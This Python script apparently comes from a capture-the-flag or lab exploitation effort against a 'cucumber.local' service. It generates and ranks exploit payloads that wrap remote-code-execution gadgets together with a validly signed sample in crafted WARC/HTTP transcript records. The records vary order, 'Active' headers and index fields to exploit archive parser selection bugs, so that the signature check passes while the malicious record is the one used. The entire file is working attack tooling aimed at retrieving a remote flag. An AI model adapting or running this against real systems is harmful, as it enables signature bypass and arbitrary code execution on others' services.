#!/usr/bin/env python3
"""Build a compact queue for WARC/HTTP transcript inner parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-warc-http-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def sep(mode: str) -> bytes:
    return b"\r\n" if mode == "crlf" else b"\n"


def h(name: bytes, value: bytes, nl: bytes) -> bytes:
    return name + b": " + value + nl


def http_response(headers: list[tuple[bytes, bytes]], body: bytes, mode: str) -> bytes:
    nl = sep(mode)
    lines = [b"HTTP/1.1 200 OK" + nl]
    for name, value in headers:
        lines.append(h(name, value, nl))
    lines.append(h(b"Content-Length", str(len(body)).encode(), nl))
    lines.append(nl)
    lines.append(body)
    return b"".join(lines)


def warc_record(record_id: bytes, uri: bytes, headers: list[tuple[bytes, bytes]], payload: bytes, mode: str, content_type: bytes = b"application/octet-stream") -> bytes:
    nl = sep(mode)
    lines = [
        b"WARC/1.0" + nl,
        h(b"WARC-Type", b"response", nl),
        h(b"WARC-Record-ID", b"<urn:uuid:" + record_id + b">", nl),
        h(b"WARC-Target-URI", uri, nl),
        h(b"Content-Type", content_type, nl),
    ]
    for name, value in headers:
        lines.append(h(name, value, nl))
    lines.append(h(b"Content-Length", str(len(payload)).encode(), nl))
    lines.append(nl)
    lines.append(payload)
    lines.append(nl + nl)
    return b"".join(lines)


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "index_one" in pattern:
        value += 70
    if "rce_then_valid" in pattern or "active_current" in pattern or "index_zero" in pattern:
        value += 35
    if "full_inner" in pattern or "nested_http" in pattern:
        value += 25
    if rec.get("line_ending") == "crlf":
        value += 10
    value -= int(rec.get("body_len", 0)) // 700
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"line_ending:{rec.get('line_ending')}",
        f"warc_shape:{rec.get('warc_shape')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", b"Save", b"Digest"),
        ("payload_sig", b"Payload", b"Sig"),
        ("data_hash", b"Data", b"Hash"),
    ]
    line_modes = ["crlf", "lf"]
    rows: list[tuple[str, str, str, str, bytes]] = []
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest

    for fieldset, payload_key, digest_key in fieldsets:
        for mode in line_modes:
            valid_headers = [(payload_key, valid_b64), (digest_key, valid_digest)]
            rce_headers = [(payload_key, rce_b64), (digest_key, valid_digest)]
            valid_http = http_response(valid_headers, b"", mode)
            rce_http = http_response(rce_headers, b"", mode)
            rows.extend(
                [
                    (
                        "warc_header_records_valid_then_rce",
                        fieldset,
                        mode,
                        "warc_headers",
                        warc_record(b"00000000-0000-0000-0000-000000000001", b"http://cucumber.local/current", valid_headers, b"", mode)
                        + warc_record(b"00000000-0000-0000-0000-000000000002", b"http://cucumber.local/next", rce_headers, b"", mode)
                        + warc_record(b"00000000-0000-0000-0000-000000000003", b"http://cucumber.local/active", [(b"Active", b"next")], b"", mode),
                    ),
                    (
                        "warc_header_records_rce_then_valid",
                        fieldset,
                        mode,
                        "warc_headers",
                        warc_record(b"00000000-0000-0000-0000-000000000002", b"http://cucumber.local/next", rce_headers, b"", mode)
                        + warc_record(b"00000000-0000-0000-0000-000000000001", b"http://cucumber.local/current", valid_headers, b"", mode)
                        + warc_record(b"00000000-0000-0000-0000-000000000003", b"http://cucumber.local/active", [(b"Active", b"current")], b"", mode),
                    ),
                    (
                        "warc_nested_http_valid_then_rce",
                        fieldset,
                        mode,
                        "nested_http",
                        warc_record(b"00000000-0000-0000-0000-000000000004", b"http://cucumber.local/current", [], valid_http, mode, b"application/http; msgtype=response")
                        + warc_record(b"00000000-0000-0000-0000-000000000005", b"http://cucumber.local/next", [], rce_http, mode, b"application/http; msgtype=response")
                        + warc_record(b"00000000-0000-0000-0000-000000000006", b"http://cucumber.local/active", [(b"Active", b"next")], b"", mode),
                    ),
                    (
                        "warc_nested_http_rce_then_valid",
                        fieldset,
                        mode,
                        "nested_http",
                        warc_record(b"00000000-0000-0000-0000-000000000005", b"http://cucumber.local/next", [], rce_http, mode, b"application/http; msgtype=response")
                        + warc_record(b"00000000-0000-0000-0000-000000000004", b"http://cucumber.local/current", [], valid_http, mode, b"application/http; msgtype=response")
                        + warc_record(b"00000000-0000-0000-0000-000000000006", b"http://cucumber.local/active", [(b"Active", b"current")], b"", mode),
                    ),
                    (
                        "warc_index_one",
                        fieldset,
                        mode,
                        "indexed",
                        warc_record(b"00000000-0000-0000-0000-000000000010", b"http://cucumber.local/0", valid_headers, b"", mode)
                        + warc_record(b"00000000-0000-0000-0000-000000000011", b"http://cucumber.local/1", rce_headers, b"", mode)
                        + warc_record(b"00000000-0000-0000-0000-000000000012", b"http://cucumber.local/active", [(b"Active-Index", b"1")], b"", mode),
                    ),
                    (
                        "warc_index_zero",
                        fieldset,
                        mode,
                        "indexed",
                        warc_record(b"00000000-0000-0000-0000-000000000011", b"http://cucumber.local/1", rce_headers, b"", mode)
                        + warc_record(b"00000000-0000-0000-0000-000000000010", b"http://cucumber.local/0", valid_headers, b"", mode)
                        + warc_record(b"00000000-0000-0000-0000-000000000012", b"http://cucumber.local/active", [(b"Active-Index", b"0")], b"", mode),
                    ),
                ]
            )

    for mode in line_modes:
        rows.extend(
            [
                (
                    "warc_full_inner_valid_then_rce",
                    "inner",
                    mode,
                    "full_inner_body",
                    warc_record(b"00000000-0000-0000-0000-000000000020", b"http://cucumber.local/current", [], valid_inner, mode)
                    + warc_record(b"00000000-0000-0000-0000-000000000021", b"http://cucumber.local/next", [], rce_inner, mode)
                    + warc_record(b"00000000-0000-0000-0000-000000000022", b"http://cucumber.local/active", [(b"Active", b"next")], b"", mode),
                ),
                (
                    "warc_full_inner_rce_then_valid",
                    "inner",
                    mode,
                    "full_inner_body",
                    warc_record(b"00000000-0000-0000-0000-000000000021", b"http://cucumber.local/next", [], rce_inner, mode)
                    + warc_record(b"00000000-0000-0000-0000-000000000020", b"http://cucumber.local/current", [], valid_inner, mode)
                    + warc_record(b"00000000-0000-0000-0000-000000000022", b"http://cucumber.local/active", [(b"Active", b"current")], b"", mode),
                ),
            ]
        )
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, line_ending, warc_shape, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_warc_http_{pattern_name}_{fieldset}_{line_ending}_{warc_shape}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_warc_http",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "line_ending": line_ending,
                    "warc_shape": warc_shape,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in WARC/HTTP transcript records to target archive parser selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["selected_file"] = str(dst.relative_to(HERE))
        rec["inner_warc_http_rank"] = idx
        rec["inner_warc_http_score"] = score(rec)
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "line_endings": {}, "warc_shapes": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("line_endings", str(rec.get("line_ending"))),
            ("warc_shapes", str(rec.get("warc_shape"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
